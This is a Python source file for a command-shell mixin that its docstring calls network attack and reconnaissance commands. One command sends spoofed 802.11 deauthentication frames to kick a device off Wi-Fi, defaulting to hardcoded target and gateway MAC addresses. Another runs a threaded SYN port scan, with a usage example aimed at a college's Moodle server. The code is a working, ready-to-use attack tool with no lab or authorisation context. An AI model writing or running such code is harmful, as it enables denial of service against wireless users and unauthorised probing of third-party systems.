import socket
import threading
import msvcrt
import concurrent.futures
from urllib.parse import urlparse
from scapy.all import sr1, IP, TCP, RadioTap, Dot11, Dot11Deauth, sendp


class NetworkCommands:
    """
    Mixin class providing network attack and reconnaissance commands.

    Combines Wi-Fi deauthentication and TCP SYN port scanning into a single
    mixin for use with cmd.Cmd via multiple inheritance.

    Requirements:
        - Must be run with Administrator / root privileges
        - Npcap (Windows) or libpcap (Linux) must be installed
        - do_deauth requires a monitor-mode interface (wlan0mon)
    """

    def do_deauth(self, arg: str) -> None:
        """
        Send 802.11 deauthentication packets to kick a device off a network.

        Constructs a spoofed Dot11 deauth frame using the target and gateway
        MAC addresses, then sends 100 packets at 0.1s intervals over the
        monitor-mode interface (wlan0mon).

        Usage:
            deauth                    # uses default hardcoded target MAC
            deauth <target_mac>       # e.g. deauth aa:bb:cc:dd:ee:ff

        Args:
            arg (str): Target device MAC address. If empty, falls back to
                       the hardcoded default "00:ae:fa:81:e2:5e".

        Example:
            devtools>> deauth aa:bb:cc:dd:ee:ff
        """
        target_mac = arg if arg else "00:ae:fa:81:e2:5e"
        gateway_mac = "e8:94:f6:c4:97:3f"

        print(f"[*] Sending 100 deauth packets to {target_mac}...")

        # Build the deauth frame: RadioTap header / Dot11 frame / Deauth body
        dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
        packet = RadioTap() / dot11 / Dot11Deauth(reason=7)

        try:
            sendp(packet, inter=0.1, count=100, iface="wlan0mon", verbose=1)
        except Exception as e:
            print(f"[!] Error: {e}")

    def do_portscan(self, arg: str) -> None:
        """
        Perform a TCP SYN scan on ports 1-1024 of a target host.

        Resolves the target domain to an IP, then spawns up to 100 threads
        to send SYN packets in parallel. A response with SYN-ACK flags
        (0x12) indicates an open port. Press Q at any time to abort.

        How it works:
            1. Strips http:// or https:// from the input if present
            2. Resolves the hostname to an IP via DNS
            3. Starts a background thread listening for Q keypress
            4. Fans out SYN packets across a thread pool
            5. Prints each open port as it is discovered
            6. Prints a summary when complete or aborted

        Usage:
            portscan <domain_or_ip>
            portscan example.com
            portscan http://example.com      # http:// is stripped automatically
            portscan 192.168.1.1

        Args:
            arg (str): Target domain name or IP address. Full URLs with
                       http:// or https:// are accepted and stripped.

        Example:
            devtools>> portscan example.com
            devtools>> portscan http://moodle.mitsgwalior.in
        """
        # ── Sanitise input ────────────────────────────────────────────────
        raw = arg.strip()
        if raw.startswith("http://") or raw.startswith("https://"):
            raw = urlparse(raw).hostname  # extract bare hostname from URL
        if not raw:
            print("Usage: portscan <domain_or_ip>")
            return

        # ── DNS resolution ────────────────────────────────────────────────
        # Scapy's IP() layer requires a numeric IP, not a hostname
        try:
            target_ip = socket.gethostbyname(raw)
        except socket.gaierror as e:
            print(f"[!] Could not resolve '{raw}': {e}")
            return

        print(f"[*] Target   : {raw}")
        print(f"[*] Resolved : {target_ip}")
        print(f"[*] SYN scanning ports 1-1024... (press Q to stop)\n")

        # ── Quit flag shared between all threads ──────────────────────────
        quit_flag = threading.Event()

        def listen_for_quit() -> None:
            """
            Background thread that polls for a Q keypress.

            Uses msvcrt.kbhit() (non-blocking) so it does not stall the
            main thread. Sets quit_flag when Q is detected, which signals
            all scan threads and the result-collection loop to stop early.
            """
            while not quit_flag.is_set():
                if msvcrt.kbhit():
                    if msvcrt.getch().decode(errors="ignore").lower() == "q":
                        quit_flag.set()
                        print("\n[!] Q pressed — stopping scan...")

        threading.Thread(target=listen_for_quit, daemon=True).start()

        def syn_scan(port: int) -> int | None:
            """
            Send a single TCP SYN packet to the given port and check response.

            Returns the port number if it is open (SYN-ACK received),
            or None if closed, filtered, or if the quit flag is set.

            Args:
                port (int): Port number to probe (1-1024).

            Returns:
                int | None: The open port number, or None if not open.
            """
            if quit_flag.is_set():
                return None  # abort early if Q was pressed

            resp = sr1(
                IP(dst=target_ip) / TCP(dport=port, flags="S"),
                timeout=0.5,
                verbose=0
            )

            # SYN-ACK flags = 0x12 (SYN=0x02 + ACK=0x10) → port is open
            if resp and resp.haslayer(TCP) and resp[TCP].flags == 0x12:
                return port
            return None

        # ── Parallel scan ─────────────────────────────────────────────────
        open_ports = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=100) as executor:
            for port in executor.map(syn_scan, range(1, 1025)):
                if quit_flag.is_set():
                    break  # stop processing results if user pressed Q
                if port:
                    print(f"  [+] Port {port} is OPEN")
                    open_ports.append(port)

        # Signal listener thread to stop if scan finished naturally
        quit_flag.set()
        print(f"\n[*] Done. {len(open_ports)} open port(s) found.")